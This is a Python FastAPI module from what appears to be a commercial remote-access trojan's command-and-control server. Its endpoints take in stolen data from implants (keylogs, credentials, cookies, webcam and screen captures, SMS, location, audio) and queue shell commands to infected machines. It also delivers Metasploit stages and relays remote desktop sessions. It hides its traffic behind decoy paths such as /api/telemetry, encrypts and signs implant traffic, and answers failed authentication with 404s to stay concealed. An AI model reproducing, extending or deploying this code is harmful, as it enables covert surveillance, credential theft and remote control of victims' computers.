import asyncio
import hmac
import hashlib
import io
import json
import os
import re
import secrets
import time
from datetime import datetime
from pathlib import Path

# Track last DB last_seen update per session (rate-limit to once per 30s)
_http_db_touch: dict[str, int] = {}
# Track last check-in DB write per build_id (rate-limit to once per 60s)
_build_checkin_touch: dict[str, int] = {}

# One-time download tickets: ticket_hex → (user_id | None, resolved_path_str, expiry_ts)
# user_id None means admin-issued (any admin can redeem); expiry 15 min
_dl_tickets: dict[str, tuple[str | None, str, float]] = {}

from fastapi import APIRouter, HTTPException, Request
from fastapi.responses import FileResponse, Response
from PIL import Image

from ..sessions import ExfilSession
from .. import database as db
from ..relay import relay_exfil, relay_session_new
from ..loot import process_exfil
from ..audit import log_action
from ..exfil_crypto import read_exfil_bytes, write_exfil_bytes
from ..state import (
    TAG_SUBDIRS, CONTENT_TYPES, get_exfil_dir,
    shell_sessions, http_sessions, http_sessions_rev,
    http_pending_cmds, http_shell_inputs, http_shell_outputs,
    http_desktop_viewers, http_desktop_inputs,
    exfil_events, broadcast_live, close_session,
    verify_http_auth, _tag_from_filename,
    get_user_id_for_build_token, get_request_user_id, is_admin,
    seal_session_keys, server_sign_keys, gate_token_to_id,
)
from ..permissions import check_session_count
from ..http_utils import request_json

router = APIRouter()


async def _check_session_limit(user_id: str | None, build_token: str | None = None) -> str | None:
    if not user_id:
        return None
    perms = await db.get_user_permissions(user_id)
    total = sum(1 for s in shell_sessions.values() if getattr(s, "user_id", None) == user_id)
    build_sessions = 0
    if build_token:
        build_sessions = sum(
            1 for s in shell_sessions.values()
            if getattr(s, "build_token", None) == build_token)
    return check_session_count(perms, total, build_sessions)


def _resolve_exfil(rel_path: str) -> Path:
    edir = get_exfil_dir()
    path = (edir / rel_path).resolve()
    if not path.is_relative_to(edir.resolve()):
        raise HTTPException(403, "Access denied")
    if not path.exists() or not path.is_file():
        raise HTTPException(404, "File not found")
    return path



async def _get_allowed_sessions(request: Request) -> set[str] | None:
    if is_admin(request):
        return None
    user_id = get_request_user_id(request)
    if not user_id:
        return set()
    active = {sid for sid, s in shell_sessions.items() if getattr(s, "user_id", None) == user_id}
    historical = await db.get_db_sessions(user_id=user_id, admin=False)
    return active | {row["id"] for row in historical}


@router.get("/api/exfil/sessions")
async def exfil_sessions_list(request: Request):
    allowed = await _get_allowed_sessions(request)
    sessions = []
    _edir = get_exfil_dir()
    if not _edir.exists():
        return sessions
    for d in sorted(_edir.rglob('*'), key=lambda x: x.stat().st_mtime, reverse=True):
        if not d.is_dir():
            continue
        rel = d.relative_to(_edir)
        if len(rel.parts) < 1:
            continue
        folder_name = str(rel).replace("\\", "/")
        if allowed is not None:
            if not any(folder_name.startswith(s) or s.startswith(folder_name) for s in allowed):
                continue
        file_count = sum(1 for f in d.rglob('*') if f.is_file() and f.suffix != '.meta')
        if file_count == 0:
            continue
        parts = d.name.split('_', 1)
        label = f"{parts[1]} @ {parts[0]}" if len(parts) == 2 else d.name
        sessions.append({"folder": d.name, "label": label, "file_count": file_count})
    return sessions


@router.get("/api/exfil/list")
async def exfil_list(request: Request, after: int = 0):
    allowed = await _get_allowed_sessions(request)
    files = []
    _edir = get_exfil_dir()
    if _edir.exists():
        for p in sorted(_edir.rglob('*'), key=lambda x: x.stat().st_mtime if x.is_file() else 0, reverse=True):
            if not p.is_file() or p.suffix == '.meta':
                continue
            stat     = p.stat()
            ts       = int(stat.st_mtime)
            if after > 0 and ts < after:
                break
            rel      = p.relative_to(_edir)
            rel_path = str(rel).replace('\\', '/')
            session  = rel.parts[0] if len(rel.parts) > 1 else ""
            if allowed is not None and session not in allowed:
                continue
            orig_path = ""
            meta_p = p.parent / (p.name + ".meta")
            if meta_p.exists():
                try:
                    orig_path = json.loads(meta_p.read_text()).get("orig_path", "")
                except Exception:
                    pass
            files.append({
                "filename":  p.name,
                "rel_path":  rel_path,
                "session":   session,
                "tag":       _tag_from_filename(p.name),
                "size":      stat.st_size,
                "ts":        ts,
                "orig_path": orig_path,
            })

    # Append remote (spoke) exfil
    from .. import database as _db2
    from ..state import IS_HUB
    if IS_HUB:
        remote_rows = await _db2.get_remote_exfil(
            session_ids=list(allowed) if allowed is not None else None,
        )
        from ..spoke_hub import connected_spokes
        from ..state import SPOKE_SECRET
        import hmac as _hmac, hashlib as _hashlib
        for row in remote_rows:
            if after > 0 and row.get("ts", 0) < after:
                continue
            spoke_id = row["spoke_id"]
            rel_path = row.get("rel_path", "")
            # Build signed download URL for operator
            token = ""
            if rel_path and SPOKE_SECRET:
                token = _hmac.new(
                    SPOKE_SECRET.encode(),
                    f"{spoke_id}:{rel_path}".encode(),
                    _hashlib.sha256,
                ).hexdigest()
            files.append({
                "filename": row.get("filename", ""),
                "rel_path": rel_path,
                "session":  row.get("session_id", ""),
                "tag":      row.get("tag", "FILE"),
                "size":     row.get("size", 0),
                "ts":       row.get("ts", 0),
                "spoke_id": spoke_id,
                "spoke_token": token,
                "spoke_online": spoke_id in connected_spokes,
            })

    files.sort(key=lambda f: f.get("ts", 0), reverse=True)
    return files


async def _check_exfil_ownership(rel_path: str, request) -> None:
    if is_admin(request):
        return
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    # Path is {session_folder}/subdir/file — check the session folder is accessible
    session_folder = rel_path.lstrip("/").split("/")[0]
    allowed = await _get_allowed_sessions(request)
    if allowed is not None and session_folder not in allowed:
        raise HTTPException(403, "Access denied")


@router.get("/api/exfil/file/{rel_path:path}")
async def exfil_serve(rel_path: str, request: Request, download: bool = False):
    await _check_exfil_ownership(rel_path, request)
    path  = _resolve_exfil(rel_path)
    ext   = path.suffix.lower()
    ctype = CONTENT_TYPES.get(ext, "application/octet-stream")
    body  = read_exfil_bytes(path)  # decrypts when the file is encrypted
    if download:
        return Response(
            content=body,
            media_type=ctype,
            headers={"Content-Disposition": f'attachment; filename="{path.name}"'},
        )
    return Response(content=body, media_type=ctype)


def _thumb_dir() -> Path:
    return get_exfil_dir() / ".thumbs"


# 1x1 transparent GIF. The feed can still list a file that has since been
# removed; a 404 there is only console noise, so send this instead.
_MISSING_THUMB = (
    b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00"
    b",\x00\x00\x00\x00\x00\x00\x00\x00\x00"
)


@router.get("/api/exfil/thumb/{rel_path:path}")
async def exfil_thumb(rel_path: str, request: Request, w: int = 320):
    await _check_exfil_ownership(rel_path, request)
    try:
        path = _resolve_exfil(rel_path)
    except HTTPException as exc:
        if exc.status_code == 404:
            return Response(content=_MISSING_THUMB, media_type="image/gif",
                            headers={"Cache-Control": "no-store"})
        raise
    w = min(max(w, 64), 1920)

    thumb_name = rel_path.replace("/", "_") + f"_{w}.jpg"
    td = _thumb_dir()
    thumb_path = td / thumb_name
    if thumb_path.exists() and thumb_path.stat().st_mtime >= path.stat().st_mtime:
        return Response(content=read_exfil_bytes(thumb_path), media_type="image/jpeg")

    try:
        # PIL needs a file object, so hand it the decrypted bytes.
        img = Image.open(io.BytesIO(read_exfil_bytes(path)))
        ratio = w / img.width
        h = int(img.height * ratio)
        img = img.resize((w, h), Image.LANCZOS)
        if img.mode != "RGB":
            img = img.convert("RGB")
        td.mkdir(parents=True, exist_ok=True)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=75)
        write_exfil_bytes(thumb_path, buf.getvalue())
        return Response(content=buf.getvalue(), media_type="image/jpeg")
    except Exception:
        return Response(content=read_exfil_bytes(path),
                        media_type=CONTENT_TYPES.get(path.suffix.lower(), "application/octet-stream"))


@router.delete("/api/exfil/file/{rel_path:path}")
async def exfil_delete(rel_path: str, request: Request):
    await _check_exfil_ownership(rel_path, request)
    path = _resolve_exfil(rel_path)
    path.unlink()
    meta = path.parent / (path.name + ".meta")
    if meta.exists():
        meta.unlink()
    return {"deleted": rel_path}


def _prune_dl_tickets():
    now = time.time()
    expired = [k for k, v in _dl_tickets.items() if v[2] < now]
    for k in expired:
        _dl_tickets.pop(k, None)


@router.post("/api/exfil/dl-ticket")
async def create_dl_ticket(request: Request):
    """Issue a short-lived, opaque download ticket for a specific exfil file.
    Ticket URL reveals no path or JWT — use GET /api/exfil/dl/{ticket} to redeem.
    """
    body = await request_json(request)
    rel_path = body.get("rel_path", "")
    if not rel_path:
        raise HTTPException(400, "rel_path required")
    await _check_exfil_ownership(rel_path, request)
    path = _resolve_exfil(rel_path)
    user_id = get_request_user_id(request)
    _prune_dl_tickets()
    ticket = secrets.token_hex(24)
    _dl_tickets[ticket] = (user_id, str(path), time.time() + 900)
    return {"ticket": ticket, "expires_in": 900}


@router.get("/api/exfil/dl/{ticket}")
async def redeem_dl_ticket(ticket: str, request: Request):
    """Redeem an opaque download ticket.  No JWT needed — ticket IS the credential."""
    _prune_dl_tickets()
    entry = _dl_tickets.pop(ticket, None)
    if not entry:
        raise HTTPException(404, "Invalid or expired download link")
    _uid_at_issue, file_path_str, expiry = entry
    if time.time() > expiry:
        raise HTTPException(410, "Download link expired")
    # The ticket itself is the credential (192-bit random, single-use, 15-min TTL).
    # No JWT check here — browser navigation carries no auth headers by design.
    file_path = Path(file_path_str)
    # Re-verify the stored path is still within the exfil dir (defense in depth)
    if not file_path.is_relative_to(get_exfil_dir().resolve()):
        raise HTTPException(403, "Access denied")
    if not file_path.exists():
        raise HTTPException(404, "File not found")
    return Response(
        content=read_exfil_bytes(file_path),
        media_type=CONTENT_TYPES.get(file_path.suffix.lower(), "application/octet-stream"),
        headers={"Content-Disposition": f'attachment; filename="{file_path.name}"'},
    )


@router.get("/api/exfil/archives")
async def list_exfil_archives(request: Request):
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")
    archives = await db.get_exfil_archives(user_id=user_id)
    return archives


@router.post("/api/exfil/archive-now")
async def trigger_exfil_archive(request: Request):
    user_id = get_request_user_id(request)
    if not user_id:
        raise HTTPException(401, "Not authenticated")
    from ..exfil_archiver import archive_user_exfil
    asyncio.create_task(archive_user_exfil(user_id, triggered_by="manual"))
    return {"ok": True, "message": "Archive started — check notifications when complete"}


@router.post("/api/report")
async def http_exfil_upload(request: Request):
    if not verify_http_auth(request):
        print(f"[report] AUTH FAIL token={request.headers.get('X-Grevikt-Build','')[:8]}")
        raise HTTPException(404, "Not found")

    owner_uid = get_user_id_for_build_token(request)
    if owner_uid and not await db.is_license_active(owner_uid):
        print(f"[report] LICENSE FAIL uid={owner_uid}")
        raise HTTPException(404, "Not found")

    sid = request.headers.get("X-ID", "").strip()[:32]
    tag = request.headers.get("X-Tag", "DATA").strip().upper()[:32]
    # The wire is HTTPS now, and each relay names the real path it used.
    via = (request.headers.get("X-Via") or "https").strip().lower()[:16] or "https"
    print(f"[report] tag={tag} sid={sid[:8]} uid={owner_uid} via={via}")
    if not sid:
        return {"ok": False, "err": "missing X-ID"}

    data = await request.body()
    # A build can encode its body (HTTP profile). Nothing else changes.
    if (request.headers.get("X-Enc") or "").strip().lower() == "b64":
        import base64 as _b64
        try:
            data = _b64.b64decode(data, validate=False)
        except Exception:
            return {"ok": False, "err": "bad base64 body"}
    if not data:
        return {"ok": True}

    addr = (request.headers.get("CF-Connecting-IP") or
            request.headers.get("X-Forwarded-For", "").split(",")[0].strip() or
            (request.client.host if request.client else "unknown"))

    if tag == "SEAL":
        token = request.headers.get("X-Grevikt-Build", "")
        build = await db.get_build_by_token(token) if token else None
        pem = build.get("saas_privkey_pem", "") if build else ""
        if not pem:
            return {"ok": False}
        try:
            from cryptography.hazmat.primitives import serialization as _ser
            from cryptography.hazmat.primitives.asymmetric import padding as _apad
            from cryptography.hazmat.primitives import hashes as _h
            privkey = _ser.load_pem_private_key(pem.encode(), password=None)
            # Try multiple padding modes for compatibility with different build versions:
            # 1. OAEP-SHA256+MGF1-SHA256 (correct/new builds)
            # 2. OAEP-SHA256+MGF1-SHA1 (older builds without explicit MGF1 set)
            # 3. PKCS1v15 (builds where EVP_PKEY_CTX_ctrl fails silently in OpenSSL 3)
            session_key = None
            for _padding in [
                _apad.OAEP(mgf=_apad.MGF1(algorithm=_h.SHA256()), algorithm=_h.SHA256(), label=None),
                _apad.OAEP(mgf=_apad.MGF1(algorithm=_h.SHA1()), algorithm=_h.SHA256(), label=None),
                _apad.PKCS1v15(),
            ]:
                try:
                    session_key = privkey.decrypt(data, _padding)
                    break
                except Exception:
                    continue
            if session_key is None:
                raise ValueError("all padding modes failed")
            print(f"[seal] sid={sid[:8]} data_len={len(data)} session_key_len={len(session_key)}")
            if len(session_key) == 32:
                seal_session_keys[sid] = session_key
                await db.update_live_session_seal_key(sid, session_key)
                print(f"[seal] stored key for sid={sid[:8]}")
        except Exception as _e:
            print(f"[seal] FAILED sid={sid[:8]} data_len={len(data)} data_hex={data[:16].hex()} err={_e}")
            return {"ok": False}
        return {"ok": True}

    if sid in seal_session_keys and request.headers.get("X-Seal") == "1" and len(data) > 16:
        try:
            from cryptography.hazmat.primitives.ciphers import Cipher as _Ci, algorithms as _alg, modes as _mo
            from cryptography.hazmat.primitives.padding import PKCS7 as _P7
            iv, ct = data[:16], data[16:]
            dec = _Ci(_alg.AES(seal_session_keys[sid]), _mo.CBC(iv)).decryptor()
            padded = dec.update(ct) + dec.finalize()
            unp = _P7(128).unpadder()
            data = unp.update(padded) + unp.finalize()
        except Exception:
            pass

    if tag == "SRVAUTH":
        if not data or len(data) != 32:
            return Response(content=b"", media_type="application/octet-stream")
        token = request.headers.get("X-Grevikt-Build", "")
        sign_pem = server_sign_keys.get(token, "")
        if not sign_pem:
            build = await db.get_build_by_token(token) if token else None
            sign_pem = build.get("server_sign_privkey_pem", "") if build else ""
        if not sign_pem:
            return Response(content=b"", media_type="application/octet-stream")
        try:
            from cryptography.hazmat.primitives import serialization as _ser
            from cryptography.hazmat.primitives.asymmetric import padding as _apad
            from cryptography.hazmat.primitives import hashes as _h
            privkey = _ser.load_pem_private_key(sign_pem.encode(), password=None)
            sig = privkey.sign(data, _apad.PKCS1v15(), _h.SHA256())
            return Response(content=sig, media_type="application/octet-stream")
        except Exception:
            return Response(content=b"", media_type="application/octet-stream")

    folder = http_sessions.get(sid)
    if folder:
        sess = shell_sessions.get(folder)
        if sess:
            sess.last_seen = int(time.time())

    if tag == "IDENT":
        text  = data.decode("utf-8", errors="replace").strip()
        parts = text.split("\n")
        hostname = re.sub(r"[^A-Za-z0-9\-_]", "_", parts[0][:32]) if parts else "unknown"
        username = re.sub(r"[^A-Za-z0-9\-_]", "_", parts[1][:32]) if len(parts) > 1 else "unknown"
        os_type  = parts[2].strip().lower()[:16] if len(parts) > 2 else ""
        if not os_type:
            os_type = "android" if username == "android" else "desktop"
        folder   = f"{addr}_{hostname}_{username}"
        (get_exfil_dir() / folder).mkdir(parents=True, exist_ok=True)

        if folder not in shell_sessions:
            limit_err = await _check_session_limit(owner_uid)
            if limit_err:
                return Response(status_code=429, content=limit_err)
            http_sessions[sid]     = folder
            http_sessions_rev[folder] = sid
            esess     = ExfilSession(folder, addr, None, user_id=owner_uid, os_type=os_type)
            esess.via = via
            shell_sessions[folder] = esess
            await broadcast_live({"type": "session_new", "id": folder,
                                   "addr": addr, "ts": esess.connected_at,
                                   "via": via, "os": os_type})
            await relay_session_new(owner_uid, folder, addr)
            await log_action(owner_uid or "implant", "session_new",
                             {"session_id": folder, "addr": addr, "os": os_type},
                             session_id=folder, ip=addr)
            from ..playbook import check_playbook_triggers
            asyncio.create_task(check_playbook_triggers(
                "on_session_new", {"session_id": folder, "os": os_type}))
        elif sid not in http_sessions:
            old_sid = http_sessions_rev.get(folder)
            if old_sid and old_sid != sid:
                http_sessions.pop(old_sid, None)
                http_pending_cmds.pop(old_sid, None)
                http_shell_inputs.pop(old_sid, None)
                http_shell_outputs.pop(old_sid, None)
                seal_session_keys.pop(old_sid, None)
                await db.delete_live_session(old_sid)
                shell_sessions.pop(folder, None)
                await broadcast_live({"type": "session_closed", "id": folder})

                http_sessions[sid] = folder
                http_sessions_rev[folder] = sid
                esess = ExfilSession(folder, addr, None, user_id=owner_uid, os_type=os_type)
                esess.via = via
                shell_sessions[folder] = esess
                await broadcast_live({"type": "session_new", "id": folder,
                                       "addr": addr, "ts": esess.connected_at,
                                       "via": via, "os": os_type})
                await relay_session_new(owner_uid, folder, addr)
                await log_action(owner_uid or "implant", "session_replaced",
                                 {"session_id": folder, "addr": addr, "os": os_type},
                                 session_id=folder, ip=addr)
            else:
                http_sessions[sid]        = folder
                http_sessions_rev[folder] = sid
                existing = shell_sessions.get(folder)
                if existing and not getattr(existing, "user_id", None) and owner_uid:
                    existing.user_id = owner_uid

        await db.save_live_session(sid, folder, addr, owner_uid or "", os_type)
        gate_tok = request.headers.get("X-Gate-Token", "")
        http_gate_id = gate_token_to_id.get(gate_tok) if gate_tok else None
        try:
            await db.upsert_session(folder, owner_uid or "", addr=addr,
                                    transport_via=via, os_type=os_type,
                                    gate_id=http_gate_id)
        except Exception:
            pass
        return {"ok": True}

    folder = http_sessions.get(sid)
    if not folder:
        safe = re.sub(r"[^A-Za-z0-9\-_]", "_", addr)
        folder = f"{safe}_http_{sid[:8]}"
        http_sessions[sid]        = folder
        http_sessions_rev[folder] = sid
        (get_exfil_dir() / folder).mkdir(parents=True, exist_ok=True)
        if folder not in shell_sessions:
            limit_err = await _check_session_limit(owner_uid)
            if limit_err:
                return Response(status_code=429, content=limit_err)
            esess     = ExfilSession(folder, addr, None, user_id=owner_uid)
            esess.via = via
            shell_sessions[folder] = esess
            await broadcast_live({"type": "session_new", "id": folder,
                                   "addr": addr, "ts": esess.connected_at, "via": via})

    # Route MSFX frames to the active tunnel's recv_queue
    if tag == "MSFX":
        sess = shell_sessions.get(folder)
        if sess and getattr(sess, "msf_tunnel", None):
            await sess.msf_tunnel.recv_queue.put(data)
            print(f"[report] MSFX {len(data)}B → recv_queue for {folder[:20]}")
        return {"ok": True}

    if owner_uid:
        perms = await db.get_user_permissions(owner_uid)
        max_exfil_mb = perms.get("max_exfil_size_mb", 0) if perms else 0
        if max_exfil_mb > 0 and len(data) > max_exfil_mb * 1024 * 1024:
            return {"ok": False, "err": "exfil_size_exceeded"}

    ts  = datetime.now().strftime("%Y%m%d_%H%M%S")
    pid = str(int(time.time() * 1000) % 100000)

    base = get_exfil_dir() / folder
    subdir   = TAG_SUBDIRS.get(tag, "misc")
    save_dir = base / subdir
    save_dir.mkdir(parents=True, exist_ok=True)

    orig_path = ""
    if tag == "FILE":
        nl = data.find(b"\n")
        if nl > 0:
            orig_path = data[:nl].decode("utf-8", errors="replace").strip()
            data      = data[nl + 1:]
            basename  = orig_path.replace("\\", "/").split("/")[-1]
            safe      = re.sub(r"[^A-Za-z0-9._\-]", "_", basename)[:80] or "file"
            name      = f"file_{ts}_{pid}_{safe}"
        else:
            name = f"file_{ts}_{pid}.bin"
    elif tag == "WEBCAM":
        ext  = ".jpg" if (len(data) > 1 and data[0] == 0xFF and data[1] == 0xD8) else ".bmp"
        name = f"webcam_{ts}_{pid}{ext}"
    else:
        ext_map = {
            "SCREENSHOT": ".bmp", "KEYLOG": ".txt", "CLIPBOARD": ".txt",
            "CLIPBOARD_IMG": ".bmp", "RECON": ".txt", "AUDIO": ".wav",
            "CREDS": ".txt", "COOKIES": ".txt",
            "SMS": ".txt", "LOCATION": ".txt", "DEBUG": ".txt",
            "BOF_OUTPUT": ".txt",
        }
        ext  = ext_map.get(tag, ".bin")
        name = f"{tag.lower()}_{ts}_{pid}{ext}"

    path = save_dir / name
    path.write_bytes(data)
    if tag == "FILE" and orig_path:
        (save_dir / (name + ".meta")).write_text(
            json.dumps({"orig_path": orig_path}))

    from ..media import maybe_compress
    path = maybe_compress(tag, path)

    # Compression reads the plaintext, so encryption comes after it.
    from ..exfil_crypto import encrypt_in_place
    path = encrypt_in_place(path)
    name = path.name

    rel_path = str(path.relative_to(get_exfil_dir())).replace("\\", "/")
    event = {
        "type": "exfil", "tag": tag, "filename": name,
        "rel_path": rel_path, "session": folder,
        "size": path.stat().st_size, "orig_path": orig_path, "ts": int(time.time()),
    }
    exfil_events.append(event)
    if len(exfil_events) > 50:
        del exfil_events[:-50]
    await broadcast_live(event)
    await log_action(owner_uid or "implant", "exfil_received",
                     {"tag": tag, "filename": name, "size": len(data)},
                     session_id=folder)
    await relay_exfil(owner_uid, tag, name, data, folder, orig_path)

    if tag in ("CREDS", "FILE", "COOKIES"):
        try:
            await process_exfil(session_id=folder, filename=name, data=data)
        except Exception:
            pass

    if owner_uid:
        try:
            from ..exfil_archiver import maybe_trigger_archive
            asyncio.create_task(maybe_trigger_archive(owner_uid))
        except Exception:
            pass

    if tag == "SELFDESTRUCT":
        await close_session(folder)

    return {"ok": True}


async def _check_implant_subscription(request: Request):
    uid = get_user_id_for_build_token(request)
    if uid and not await db.is_license_active(uid):
        raise HTTPException(404, "Not found")


@router.get("/api/config/{session_id}")
async def http_cmd_poll(session_id: str, request: Request):
    if not verify_http_auth(request):
        raise HTTPException(404, "Not found")
    await _check_implant_subscription(request)

    folder = http_sessions.get(session_id)
    if not folder:
        return Response(content=b"REIDENT", media_type="application/octet-stream")
    sess = shell_sessions.get(folder)
    if sess:
        now = int(time.time())
        sess.last_seen = now
        # Periodically persist last_seen to DB so restarts don't lose liveness
        if now - _http_db_touch.get(session_id, 0) >= 30:
            _http_db_touch[session_id] = now
            asyncio.create_task(db.touch_session_last_seen(folder, now))
        # Track check-ins per build (throttled to once per 60s per token)
        _btok = request.headers.get("X-Grevikt-Build", "")
        if _btok and now - _build_checkin_touch.get(_btok[:16], 0) >= 60:
            _build_checkin_touch[_btok[:16]] = now
            _addr = (request.headers.get("CF-Connecting-IP") or
                     request.headers.get("X-Forwarded-For", "").split(",")[0].strip() or
                     (request.client.host if request.client else ""))
            async def _checkin(tok=_btok, ip=_addr):
                b = await db.get_build_by_token(tok)
                if b:
                    await db.upsert_build_checkin(b["id"], ip)
            asyncio.create_task(_checkin())
    else:
        # Orphaned mapping: http_sessions points to a folder that no longer has
        # an active ExfilSession. Clean up and tell the implant to re-identify.
        http_sessions.pop(session_id, None)
        http_sessions_rev.pop(folder, None)
        _http_db_touch.pop(session_id, None)
        return Response(content=b"REIDENT", media_type="application/octet-stream")

    all_cmds = http_pending_cmds.get(session_id, "")
    if all_cmds:
        parts = all_cmds.split("\n", 1)
        cmd = parts[0]
        if len(parts) > 1:
            http_pending_cmds[session_id] = parts[1]
        else:
            http_pending_cmds.pop(session_id, None)
    else:
        cmd = ""
        http_pending_cmds.pop(session_id, None)
    sk = seal_session_keys.get(session_id)

    if not sk:
        token = request.headers.get("X-Grevikt-Build", "")
        build = await db.get_build_by_token(token) if token else None
        needs_seal = build and build.get("saas_privkey_pem")
        if needs_seal:
            if cmd:
                prev = http_pending_cmds.get(session_id, "")
                http_pending_cmds[session_id] = (prev + "\n" + cmd).strip() if prev else cmd
            print(f"[config] sid={session_id[:8]} → RESEAL (seal key missing, build needs seal)")
            return Response(content=b"RESEAL", media_type="application/octet-stream")

    if cmd:
        print(f"[config] sid={session_id[:8]} folder={folder} → cmd={cmd!r} sk={'yes' if sk else 'no'}")

    # Check for pending MSF stage (HTTP tunnel: deliver raw binary before text cmds)
    if not cmd:
        from .exploit import _pending_http_stages
        from ..msf_relay import drain_http_pending
        stage = _pending_http_stages.pop(folder, None)
        if stage:
            frame = f"<<<MSFSTAGE:{len(stage)}>>>\n".encode() + stage + b"<<<END>>>\n"
            print(f"[config] sid={session_id[:8]} → MSFSTAGE ({len(stage)} bytes)")
            return Response(content=frame, media_type="application/octet-stream")
        msfdata = await drain_http_pending(folder)
        if msfdata:
            return Response(content=msfdata, media_type="application/octet-stream")

    if not cmd:
        return Response(content="", media_type="text/plain")
    if sk:
        h = hmac.new(sk, cmd.encode(), hashlib.sha256)
        msg = (h.hexdigest() + ":" + cmd).encode()
        token = request.headers.get("X-Grevikt-Build", "")
        sign_pem = server_sign_keys.get(token, "")
        if not sign_pem:
            _build = await db.get_build_by_token(token) if token else None
            sign_pem = (_build.get("server_sign_privkey_pem", "") or "") if _build else ""
            if sign_pem:
                server_sign_keys[token] = sign_pem
                print(f"[config] sign key loaded from DB for token={token[:8]}")
        if sign_pem:
            try:
                from cryptography.hazmat.primitives import serialization as _ser
                from cryptography.hazmat.primitives.asymmetric import padding as _apad
                from cryptography.hazmat.primitives import hashes as _h
                privkey = _ser.load_pem_private_key(sign_pem.encode(), password=None)
                sig = privkey.sign(msg, _apad.PKCS1v15(), _h.SHA256())
                plaintext = sig + msg
            except Exception as e:
                print(f"[config] sign FAILED for sid={session_id[:8]}: {e}")
                plaintext = msg
        else:
            print(f"[config] no sign key for token={token[:8]} sid={session_id[:8]} — sending unsigned (implant may drop cmd)")
            plaintext = msg
        from cryptography.hazmat.primitives.ciphers import Cipher as _Ci, algorithms as _alg, modes as _mo
        from cryptography.hazmat.primitives.padding import PKCS7 as _P7
        iv = os.urandom(16)
        padder = _P7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        enc = _Ci(_alg.AES(sk), _mo.CBC(iv)).encryptor()
        ct = enc.update(padded) + enc.finalize()
        return Response(content=iv + ct, media_type="application/octet-stream")
    return Response(content=cmd, media_type="text/plain")


@router.get("/api/shell/{session_id}/in")
async def http_shell_input(session_id: str, request: Request):
    if not verify_http_auth(request):
        raise HTTPException(404, "Not found")
    await _check_implant_subscription(request)
    pending = http_shell_inputs.setdefault(session_id, [])
    if pending:
        return Response(content=pending.pop(0), media_type="text/plain")
    return Response(content="", media_type="text/plain")


# The HTTP profile rotates a build over a small set of paths. They all mean the
# same thing, so they point at the same handler.
for _alias in ("/api/sync", "/api/telemetry", "/api/v1/collect"):
    router.add_api_route(_alias, http_exfil_upload, methods=["POST"], include_in_schema=False)


@router.post("/api/shell/{session_id}/out")
async def http_shell_output(session_id: str, request: Request):
    if not verify_http_auth(request):
        raise HTTPException(404, "Not found")
    await _check_implant_subscription(request)
    data = await request.body()
    if data:
        q = http_shell_outputs.setdefault(session_id, asyncio.Queue())
        await q.put(data)
        folder = http_sessions.get(session_id)
        if folder:
            user_id = get_user_id_for_build_token(request)
            if user_id:
                asyncio.create_task(relay_exfil(
                    user_id, "SHELL", f"shell_{session_id}.txt",
                    data, folder, ""))
    return {"ok": True}


@router.post("/api/rd/frame")
async def rd_frame(request: Request):
    if not verify_http_auth(request):
        raise HTTPException(404, "Not found")
    await _check_implant_subscription(request)

    sid = request.headers.get("X-ID", "").strip()[:32]
    if not sid:
        return Response(content="", media_type="text/plain")

    folder = http_sessions.get(sid)
    if not folder:
        return Response(content="", media_type="text/plain")

    data = await request.body()

    if sid in seal_session_keys and request.headers.get("X-Seal") == "1" and data and len(data) > 16:
        try:
            from cryptography.hazmat.primitives.ciphers import Cipher as _Ci, algorithms as _alg, modes as _mo
            from cryptography.hazmat.primitives.padding import PKCS7 as _P7
            iv, ct = data[:16], data[16:]
            dec = _Ci(_alg.AES(seal_session_keys[sid]), _mo.CBC(iv)).decryptor()
            padded = dec.update(ct) + dec.finalize()
            unp = _P7(128).unpadder()
            data = unp.update(padded) + unp.finalize()
        except Exception:
            pass

    if not data or len(data) < 8:
        cmds = http_desktop_inputs.pop(folder, [])
        return Response(content="\n".join(cmds), media_type="text/plain")

    viewers = http_desktop_viewers.get(folder, set())
    dead = set()
    for ws in list(viewers):
        try:
            await ws.send_bytes(data)
        except Exception:
            dead.add(ws)
    viewers -= dead

    cmds = http_desktop_inputs.pop(folder, [])
    return Response(content="\n".join(cmds), media_type="text/plain")
